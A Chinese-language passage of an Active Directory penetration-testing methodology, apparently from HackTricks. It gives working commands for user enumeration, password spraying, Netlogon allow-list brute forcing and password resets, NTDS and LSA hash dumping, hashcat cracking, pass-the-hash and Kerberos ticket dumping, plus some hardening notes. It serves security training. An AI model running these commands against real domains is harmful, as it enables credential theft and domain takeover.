# <span class="translation-source-anchor" id="active-directory-methodology"></span>Active Directory 方法论

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>基本概述

**Active Directory** 是一项基础技术，可帮助**网络管理员**在网络中高效地创建和管理**域**、**用户**和**对象**。它经过专门设计，能够灵活扩展，便于将大量用户组织成易于管理的**组**和**子组**，同时在不同层级控制**访问权限**。

**Active Directory** 的结构由三个主要层级组成：**域**、**树**和**林**。**域**包含一组对象，例如共享同一数据库的**用户**或**设备**。**树**是通过共享结构关联起来的一组域，而**林**则由多个树组成， 这些树通过**信任关系**相互连接，构成组织结构的最高层级。在上述每个层级中，都可以指定特定的**访问**和**通信权限**。

**Active Directory** 的关键概念包括：

1. **目录** – 存储与 Active Directory 对象相关的所有信息。
2. **对象** – 指目录中的实体，包括**用户**、**组**或**共享文件夹**。
3. **域** – 作为目录对象的容器，一个**林**中可以共存多个域，每个域都维护自己的对象集合。
4. **树** – 共享同一根域的一组域。
5. **林** – Active Directory 组织结构的最高层级，由多个树组成，树之间存在**信任关系**。

**Active Directory 域服务（AD DS）** 包含一系列对网络内集中管理和通信至关重要的服务，包括：

1. **域服务** – 集中存储数据并管理**用户**与**域**之间的交互，包括**身份验证**和**搜索**功能。
2. **证书服务** – 负责安全**数字证书**的创建、分发和管理。
3. **轻型目录服务** – 通过**LDAP 协议**支持启用目录功能的应用程序。
4. **目录联合服务** – 提供**单点登录**功能，使用户能够在单个会话中通过多个 Web 应用程序的身份验证。
5. **权限管理** – 通过管控受版权保护材料的未授权传播和使用，帮助保护这些材料。
6. **DNS 服务** – 对**域名**解析至关重要。

如需了解更详细的说明，请参阅：[**TechTerms - Active Directory 定义**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Kerberos 身份验证**

要学习如何**攻击 AD**，你需要充分**理解** **Kerberos 身份验证流程**。\
[**如果你还不了解其工作原理，请阅读此页面。**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>速查表

你可以使用[https://wadcoms.github.io/](https://wadcoms.github.io)快速查看可以运行哪些命令来枚举/利用 AD。

> [!WARNING]
> Kerberos 通信通常**需要完全限定域名 (FQDN)**，以便客户端获取正确 SPN 的票证。通过 IP 地址访问计算机时，通常会回退到 NTLM，而不是 Kerberos。

## <span class="translation-source-anchor" id="recon-active-directory无凭据会话"></span><span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>侦察 Active Directory（无凭据/会话）

如果你只能访问 AD 环境，但没有任何凭据/会话，可以尝试：

- **对网络进行渗透测试：**
  - 扫描网络，查找计算机和开放端口，并尝试**利用漏洞**或从中**提取凭据**（例如，[打印机可能是很有趣的目标](ad-information-in-printers.md)）。
  - 枚举 DNS 可能会提供域中关键服务器的信息，例如 Web 服务器、打印机、共享、VPN、媒体服务器等。
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - 查看通用[**渗透测试方法**](../../generic-methodologies-and-resources/pentesting-methodology.md)，了解更多操作信息。
- **检查 SMB 服务是否允许空会话和 Guest 访问**（此方法在现代 Windows 版本上无效）：
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - 有关如何枚举 SMB 服务器的详细指南，请参阅：


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **枚举 LDAP**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - 有关如何枚举 LDAP 的详细指南，请参阅此处（**特别注意匿名访问**）：


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **投毒网络**
  - 使用 Responder[**冒充服务**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)来收集凭据
  - 通过[**滥用中继攻击**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)访问主机
  - 通过**暴露** [**evil-S**](../../generic-methodologies-and-resources/pentesting-network/spoofing-ssdp-and-upnp-devices.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856)伪造 UPnP 服务来收集凭据
- [**开源情报 (OSINT)**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html)：
  - 从域环境内的内部文档、社交媒体、服务（主要是 Web）以及公开可用的信息中提取用户名/姓名。
  - 如果你找到了公司员工的全名，可以尝试不同的 AD **用户名格式（**[**参阅此处**](https://activedirectorypro.com/active-directory-user-naming-convention/)）。最常见的格式有：_名姓_、_名.姓_、_名姓缩写_（各取 3 个字母）、_名缩写.姓缩写_、_名首字母加姓_、_名首字母.姓_、_姓名_、_姓.名_、_姓加名首字母_、_姓.名首字母_、3 个 _随机字母和 3 个随机数字_（abc123）。
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>用户枚举

- **匿名 SMB/LDAP 枚举：** 查看 [**SMB 渗透测试**](../../network-services-pentesting/pentesting-smb/index.html)和[**LDAP 渗透测试**](../../network-services-pentesting/pentesting-ldap.md)页面。
- **Kerbrute 枚举**：请求**无效用户名**时，服务器会返回**Kerberos 错误**代码 _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_，据此我们可以判断该用户名无效。**有效用户名**则会收到包含 **TGT 的 AS-REP** 响应，或者收到错误 _KRB5KDC_ERR_PREAUTH_REQUIRED_，这表示该用户需要执行预身份验证。
- **针对 MS-NRPC 的无身份验证访问**：在域控制器上使用身份验证级别 = 1（无身份验证）访问 MS-NRPC（Netlogon）接口。绑定 MS-NRPC 接口后，此方法会调用 `DsrGetDcNameEx2` 函数，无需任何凭据即可检查用户或计算机是否存在。[NauthNRPC](https://github.com/sud0Ru/NauthNRPC) 工具实现了这种枚举方式。相关研究可见[此处](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **OWA（Outlook Web Access）服务器**

如果你在网络中发现了这类服务器，也可以对其进行**用户枚举**。例如，可以使用工具 [**MailSniper**](https://github.com/dafthack/MailSniper)：

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> 你可以在[**这个 GitHub 仓库**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names)和另一个仓库（[**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)）中找到用户名列表。
>
> 不过，你应该已经在此前执行的侦察步骤中获取了**公司员工的姓名**。利用姓名和姓氏，可以使用脚本 [**namemash.py**](https://gist.github.com/superkojiman/11076951)生成可能有效的用户名。

### <span class="translation-source-anchor" id="netlogon-易受攻击通道允许列表滥用onelogon"></span><span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>滥用 Netlogon 易受攻击通道的允许列表（Onelogon）

即使 DC 上的 **Zerologon** 漏洞已修补，明确列入允许列表的账户仍可能受到**旧版/存在漏洞的 Netlogon 安全通道行为**的影响。存在风险的配置是 GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** 或与之对应的注册表值 **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**。

该值是一个 **SDDL 安全描述符**（参见[安全描述符](security-descriptors.md)）。DACL 中被授予相关 ACE 的任何账户或组都可能成为攻击目标。例如，`O:BAG:BAD:(A;;RC;;;WD)` 实际上会将 **Everyone（所有人）** 列入允许列表。

实际操作流程：

1. 通过检查 **SYSVOL/GPO**和**域控制器的实时注册表**，**识别允许列表中的主体**。
2. 将 SDDL 中找到的 SID **解析为实际的 AD 用户/计算机**，并优先检查**域控制器计算机账户**、**信任账户**和其他特权计算机。
3. 反复尝试以允许列表中的账户进行 **MS-NRPC / Netlogon 身份验证**。
4. 猜测成功后，滥用 **Netlogon 密码设置功能**重置目标账户密码（公开的概念验证代码会将其设为空字符串）。<sup>[[9]](#references)[[10]](#references)</sup>

公开样本中的快速分诊/实验室示例：

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- **扫描器**很有用，因为有效的允许列表可能存在于 **SYSVOL**、**注册表**中，或同时存在于两者中。
- 利用路径本身很重要，因为一旦识别出易受攻击的账户，**就不需要域管理员权限**。
- 攻陷 **域控制器机器帐户**（例如 `DC$`）尤其危险，因为重置该密码可能直接开启更广泛的 **AD 接管**途径。
- **暴力破解的可行性**取决于模式：公开资料描述了一种中间相遇攻击方法、在有另一个计算机帐户可用时进行的 **24 位**暴力破解，以及速度较慢的 **32 位**变体。

检测 / 加固说明：

- 审核允许列表策略，并移除所有内容，仅保留临时且明确要求的兼容性例外。
- 监控 DC 的 **System** 事件 **5827/5828/5829/5830/5831**，以发现易受攻击的 Netlogon 连接被拒绝、被发现或被策略明确允许的情况。
- 在移除旧版依赖项之前，将 `VulnerableChannelAllowList` 中的帐户视为**高风险**。

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>知道一个或多个用户名

好吧，你已经知道一个有效的用户名，但没有密码……那么试试：

- [**ASREPRoast**](asreproast.md)：如果用户**没有** _DONT_REQ_PREAUTH_ 属性，你可以为该用户**请求一条 AS_REP 消息**，其中会包含一些由该用户密码的派生值加密的数据。
- [**密码喷洒**](password-spraying.md)：让我们对每个已发现的用户尝试最**常见的密码**，也许有用户使用了弱密码（请记住密码策略!）。
  - 请注意，你也可以对 **OWA 服务器进行喷洒攻击**，尝试访问用户的邮件服务器。


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>LLMNR/NBT-NS 投毒

你或许可以通过对**网络**中的某些协议进行**投毒**，**获取**一些可供破解的质询**哈希**：


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLM 中继

Active Directory 枚举可提供用户名、电子邮件标识符和命名模式、候选主机，以及可能被诱导进行身份验证的服务。利用这些背景信息，确定可行的 NTLM [**中继攻击**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)以及进入 AD 环境的潜在路径。

### <span class="translation-source-anchor" id="netexec-workspace-驱动的-recon-与-relay-状态检查"></span><span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>NetExec 工作区驱动的侦察与中继态势检查

- 使用 **`nxcdb` 工作区**按每次安全测试任务保存 AD 侦察状态：`workspace create <name>`会在 `~/.nxc/workspaces/<name>` 下生成各协议的 SQLite 数据库（smb/mssql/winrm/ldap 等）。使用 `proto smb|mssql|winrm` 切换视图，并使用 `creds` 列出收集到的凭据。完成后手动清除敏感数据：`rm -rf ~/.nxc/workspaces/<name>`。<sup>[[6]](#references)</sup>
- 使用 **`netexec smb <cidr>`** 快速发现子网中的**域**、**操作系统版本**、**SMB 签名要求**和 **空身份验证**。显示 `(signing:False)` 的成员服务器**容易遭受中继攻击**，而 DC 通常要求启用签名。
- 直接从 NetExec 输出生成 **/etc/hosts 中的主机名**，以便于确定目标：

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- 当**SMB 中继到 DC 被**签名机制阻止时，仍要探测**LDAP**安全状况：`netexec ldap <dc>` 表示存在 `(signing:None)` / 弱通道绑定。如果 DC 要求 SMB 签名但禁用了 LDAP 签名，它仍然是可行的**中继到 LDAP**目标，可用于**无 SPN 的 RBCD**等攻击。

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>客户端打印机凭据泄露 → 批量验证域凭据

- 打印机/网页 UI 有时会在 HTML 中**嵌入经过遮蔽的管理员密码**。查看源代码/开发者工具可能会发现明文（例如 `<input value="<password>">`），从而通过 Basic 身份验证访问扫描/打印存储库。
- 获取的打印作业可能包含带有各用户密码的**明文入职文档**。测试时请保持配对关系一致：<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>窃取 NTLM 凭据

如果你能使用**空用户或来宾用户** **访问其他电脑或共享**，就可以**放置文件**（例如 SCF 文件）；如果这些文件以某种方式被访问，就会触**发对你进行 NTLM 身份验证**，这样 你就能**窃取** **NTLM 挑战**并尝试破解：


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking-与-nt-candidate-攻击"></span><span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>哈希抽取与 NT 候选攻击

**哈希抽取**会将你已持有的每个 NT 哈希视为其他较慢格式的候选密码；这些格式的密钥材料直接由 NT 哈希派生。无需对 Kerberos RC4 票据、NetNTLM 挑战或缓存凭据中的长密码短语进行暴力破解，只需将 NT 哈希输入 Hashcat 的 NT 候选模式，即可验证密码是否重复使用，而不必获知明文。在域遭到入侵后，这种方法尤其有效，因为你可以收集数千个当前及历史 NT 哈希。<sup>[[5]](#references)</sup>

以下情况可使用哈希抽取：

- 你从 DCSync、SAM/SECURITY 转储或凭据库中获得了 NT 哈希集，需要测试这些密码是否在其他域/林中重复使用。
- 你捕获了基于 RC4 的 Kerberos 材料（`$krb5tgs$23$`、`$krb5asrep$23$`）、NetNTLM 响应或 DCC/DCC2 数据。
- 你想快速证明长且无法破解的密码短语被重复使用，并立即通过 Pass-the-Hash 横向转移。

此技术**不适用于**密钥并非 NT 哈希的加密类型（例如 Kerberos etype 17/18 AES）。如果域强制仅使用 AES，就必须改用常规密码模式。

#### <span class="translation-source-anchor" id="构建-nt-hash-集合"></span><span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>构建 NT 哈希集

- **DCSync/NTDS** – 使用带历史记录选项的 `secretsdump.py`，尽可能获取最多的 NT 哈希（及其先前值）：

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  历史记录条目能大幅扩展候选集，因为 Microsoft 最多可为每个帐户存储 24 个先前的哈希。有关获取 NTDS 机密的其他方法，请参阅：

{{#ref}}
dcsync.md
{{#endref}}

- **终端缓存转储** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa`（或使用 Mimikatz `lsadump::sam /patch`）可提取本地 SAM/SECURITY 数据和缓存的域登录凭据（DCC/DCC2）。去重后，将这些哈希追加到同一个 `nt_candidates.txt` 列表中。
- **跟踪元数据** – 保留每个哈希对应的用户名/域（即使字典中只有十六进制值）。哈希匹配后，Hashcat 一旦输出成功的候选密码，你就能立即知道是哪个主体重复使用了密码。
- 优先使用来自同一林或受信任林的候选项；这样在进行哈希抽取时，出现重合的可能性最高。

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Hashcat NT 候选模式

| 哈希类型                                | 密码模式 | NT 候选模式 |
| ---------------------------------------- | ------------- | ----------------- |
| 域缓存凭据（DCC）          | 1100          | 31500             |
| 域缓存凭据 2（DCC2）       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Kerberos 5 etype 23 AS-REQ 预身份验证      | 7500          | _N/A_             |
| Kerberos 5 etype 23 TGS-REP（Kerberoast） | 13100         | 35300             |
| Kerberos 5 加密类型 23 AS-REP               | 18200         | 35400             |

Notes:

- NT 候选输入**必须保持为原始的 32 位十六进制 NT 哈希**。请禁用规则引擎（不要使用 `-r`，也不要使用混合模式），因为变换会破坏候选密钥材料。
- 这些模式本身并不会更快，但 NTLM 密钥空间（在 M3 Max 上约为 30,000 MH/s）比 Kerberos RC4（约为 300 MH/s）快约 100 倍。测试经过筛选的 NT 列表，远比在较慢格式中遍历整个密码空间省时省力。
- 务必运行**最新版本的 Hashcat**（`git clone https://github.com/hashcat/hashcat && make install`），因为 31500/31600/35300/35400 模式是最近才推出的。<sup>[[7]](#references)</sup>
- 目前没有适用于 AS-REQ 预身份验证的 NT 模式；而 AES etype（19600/19700）需要明文密码，因为其密钥是通过 PBKDF2 从 UTF-16LE 密码派生的，而非直接使用原始 NT 哈希。

#### <span class="translation-source-anchor" id="示例--kerberoast-rc4-模式-35300"></span><span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>示例 – Kerberoast RC4（模式 35300）

1. 使用低权限用户为目标 SPN 捕获 RC4 TGS（详情请参阅 Kerberoast 页面）：

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. 使用 NT 列表破解票据：

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat 会从每个 NT 候选值派生 RC4 密钥，并验证 `$krb5tgs$23$...` 数据块。匹配成功即可确认服务帐户使用了你已有的某个 NT 哈希。

3. 立即转而使用 PtH：

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   如有需要，你也可以稍后使用 `hashcat -m 1000 <matched_hash> wordlists/` 恢复明文密码。

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>示例 – 缓存凭据（模式 31600）

1. 从已攻陷的工作站转储缓存的登录凭据：

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. 将感兴趣的域用户对应的 DCC2 行复制到 `dcc2_highpriv.txt`，然后进行破解：

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. 匹配成功后会得到列表中已知的 NT 哈希，这证明缓存用户重复使用了密码。可直接将其用于 PtH（`nxc smb <dc_ip> -u highpriv -H <hash>`），或使用快速 NTLM 模式进行暴力破解以恢复密码字符串。

NetNTLM 挑战-响应（`-m 27000/27100`）和 DCC（`-m 31500`）也适用完全相同的工作流程。识别出匹配项后，你可以发起中继、SMB/WMI/WinRM PtH，或离线使用掩码/规则重新破解 NT 哈希。



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>使用凭据/会话枚举 Active Directory

在此阶段，你需要**已攻陷有效域帐户的凭据或会话。** 如果你拥有一些有效凭据，或取得了域用户的 shell，**请记住，之前介绍的选项仍然可以用来攻陷其他用户**。

开始经过身份验证的枚举之前，请先了解**Kerberos 双跳问题**。


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>枚举

攻陷一个帐户是**评估域环境的重要一步**，因为这使你能够通过身份验证来**枚举 Active Directory**：

对于[**ASREPRoast**](asreproast.md)，现在你可以找出所有可能存在漏洞的用户， 对于[**密码喷洒**](password-spraying.md)，你可以获取**所有用户名的列表**，并尝试使用被攻陷帐户的密码、空密码和新发现的潜在密码。

- 你可以使用[**CMD 进行基本侦察**](../basic-cmd-for-pentesters.md#domain-info)
- 你也可以使用[**PowerShell 进行侦察**](../basic-powershell-for-pentesters/index.html)，这样会更加隐蔽
- 你还可以[**使用 PowerView**](../basic-powershell-for-pentesters/powerview.md)提取更详细的信息
- Active Directory 侦察的另一个出色工具是[**BloodHound**](bloodhound.md)。它**不太隐蔽**（具体取决于你使用的收集方法），但**如果你不在意这一点**，非常值得一试。你可以查找哪些用户能够通过 RDP 连接、通往其他组的路径等。
  - **其他自动化 AD 枚举工具包括：** [**AD Explorer**](bloodhound.md#ad-explorer)**、** [**ADRecon**](bloodhound.md#adrecon)**、** [**Group3r**](bloodhound.md#group3r)**、** [**PingCastle**](bloodhound.md#pingcastle)。
- [**AD 的 DNS 记录**](ad-dns-records.md)，其中可能包含有用信息。
- 可用于枚举目录的**图形界面工具**是 **AdExplorer.exe**，它来自 **SysInternal** 套件。
- 你也可以使用**ldapsearch**搜索 LDAP 数据库，在 _userPassword_ 和 _unixUserPassword_ 字段中查找凭据，也可以查看用户的 _description_ 和 _info_ 备注。_info_ 中看似密码但未标明用途的字符串只能视为候选项：应单独确认其用途和有效性，并避免在常规枚举输出中泄露备注内容。其他方法请参阅 PayloadsAllTheThings 上的[AD 用户备注中的密码](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment)。
- 在授权允许的情况下，检查`\\<dc>\NETLOGON`或`\\<dc>\SYSVOL\<domain>\scripts`下**可访问的**域登录脚本和驱动器映射脚本。[Microsoft 文档](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller)介绍了 NETLOGON 共享在脚本目录方面的作用。先列出名称，再根据需要检查大小在限制范围内且可读取的脚本；不要转储整个共享，也不要在常规枚举时回显凭据值。在 PowerShell 中调用[`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) **并不能**保护脚本中以字面形式存储的密码。仅凭这一调用无法证明机密是硬编码的：应追踪其实际输入，然后分别核实帐户、凭据有效性和权限。域脚本用于远程共享审查，与本地主机枚举相互独立。
- 如果你使用的是 **Linux**，也可以使用 [**pywerview**](https://github.com/the-useless-one/pywerview) 枚举域。
- 你也可以尝试以下自动化工具：
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **提取所有域用户**

  在 Windows 中，获取所有域用户名非常容易（`net user /domain`、`Get-DomainUser` 或 `wmic useraccount get name,sid`）。在 Linux 中，可以使用：`GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` 或 `enum4linux -a -u "user" -p "password" <DC IP>`

> 虽然枚举这一节看起来篇幅不长，但它是整个过程中最重要的部分。访问这些链接（主要是 cmd、powershell、powerview 和 BloodHound 的链接），学习如何枚举域并不断练习，直到熟练掌握。在评估过程中，这是找到通往 DA 之路或判断无计可施的关键时刻。

### <span class="translation-source-anchor" id="可预测的预创建计算机账户---gmsa-密码访问"></span><span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>可预测的预创建计算机帐户 -> gMSA 密码访问

为旧式加入流程预先创建的计算机帐户可能会保留可预测的初始密码。NetExec 的 `pre2k` 模块会识别特征性的 `userAccountControl` 值 `4128`（`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`），并尝试使用小写计算机名称的前 14 个字符（不含末尾的 `$`）获取 Kerberos TGT。应将此 UAC 值视为候选对象筛选条件，而不要仅凭对象属于 **Pre-Windows 2000 Compatible Access** 组就断定其密码较弱。<sup>[[18]](#references)[[20]](#references)</sup>

使用经过身份验证的 LDAP 枚举来测试候选对象，并保存成功获取的 TGT。`ALL=True` 会将测试范围扩展到默认 `4128` 筛选条件之外的对象。<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

默认绑定/NTLM 绑定失败，**并不**意味着这一发现无效：请使用 `-k`、能解析到 DC 的 FQDN，以及与 KDC 同步的时钟进行测试。模块成功运行后，会在 `~/.nxc/modules/pre2k/` 下写入候选列表和获取到的 ccache。<sup>[[18]](#references)[[20]](#references)</sup>

攻陷计算机主体后，绘制其嵌套组成员关系和出站权限。特别是，gMSA 的 `msDS-GroupMSAMembership` 安全描述符中列出的主体可以读取 `msDS-ManagedPassword`；NetExec 的 `--gmsa` 输出会显示获准的主体；如果进行身份验证的计算机获得授权，还会返回当前 NT 哈希。<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

然后像评估其他凭据一样评估恢复的 gMSA：在尝试哈希传递之前，检查本地/域组成员关系、登录权限、SPN、委派和可访问的服务。这种基于 ACL 的获取路径不同于 [Golden gMSA/dMSA](golden-dmsa-gmsa.md)；后者是在 KDS 根密钥遭到攻陷后推导出托管密码。<sup>[[20]](#references)</sup>

计算机主体也可能对其他计算机对象或组拥有出站控制权。获取计算机主体后，分别检查其嵌套成员关系和有效 ACL：对另一计算机对象的写入权限可能允许更改帐户，而组成员关系权限则可能赋予登录角色。仅凭预置帐户标志、可预测的命名约定或 `GenericWrite` 关系，并不能证明完整的攻击路径。

文件、共享或备份中可读的 `msDS-ManagedPassword` blob 是另一种暴露途径：LDAP 读取 ACL 无法保护存储在其他位置的副本。在解释数据之前，请先验证它确实是托管密码 blob，并将此情况与授权的 LDAP 读取和 KDS 根密钥派生区分开来。

### <span class="translation-source-anchor" id="kerberoast"></span>Kerberoast 攻击

Kerberoasting 会获取服务所使用的 **TGS 票据**，这些服务与用户帐户相关联；然后对其加密进行**离线**破解——加密密钥基于用户密码。

更多信息：


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>远程连接（RDP、SSH、FTP、Win-RM 等）

获取一些凭据后，可以检查自己是否能够访问任何**计算机**。为此，可以根据端口扫描结果，使用 **CrackMapExec** 尝试通过不同协议连接多台服务器。

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>本地权限提升

如果你已攻陷凭据或获得普通域用户会话，并且能够访问域中的**任何计算机**，就应寻找**在本地提升权限并收集凭据**的途径。本地管理员权限可能使你能够从内存（LSASS）和本地存储（SAM）中**转储其他用户的哈希**。

本书中有一整页介绍 [**Windows 本地权限提升**](../windows-local-privilege-escalation/index.html)，还有一份[**检查清单**](../checklist-windows-privilege-escalation.md)。另外，别忘了使用 [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite)。

### <span class="translation-source-anchor" id="current-session-tickets"></span>当前会话票据

**不太可能**在当前用户的**票据**中找到能让你**获得访问权限**、从而访问意外资源的票据，但你可以检查：

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>NTLM 中继

拥有域凭据或用户会话后，重新审视 NTLM [**中继攻击**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)：经过身份验证的枚举和强制触发技术可以暴露在未认证侦察期间无法发现的中继路径。

### <span class="translation-source-anchor" id="在计算机共享--smb-共享中查找凭据"></span><span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>在计算机共享中查找凭据 | SMB 共享

现在你已经有了一些基本凭据，应该检查是否能**找到** AD 内共享的任何**有价值的文件**。你可以手动查找，但这是一项非常枯燥、重复的工作（如果找到数百份需要检查的文档，情况就更糟了）。

[**点击此链接，了解可以使用哪些工具。**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>窃取 NTLM 凭据

如果你能够**访问其他 PC 或共享**，就可以**放置文件**（例如 SCF 文件）；如果这些文件以某种方式被访问，就会触发 t**对你发起 NTLM 身份验证**，这样你就能**窃取** **NTLM 挑战值**并尝试破解：


{{#ref}}
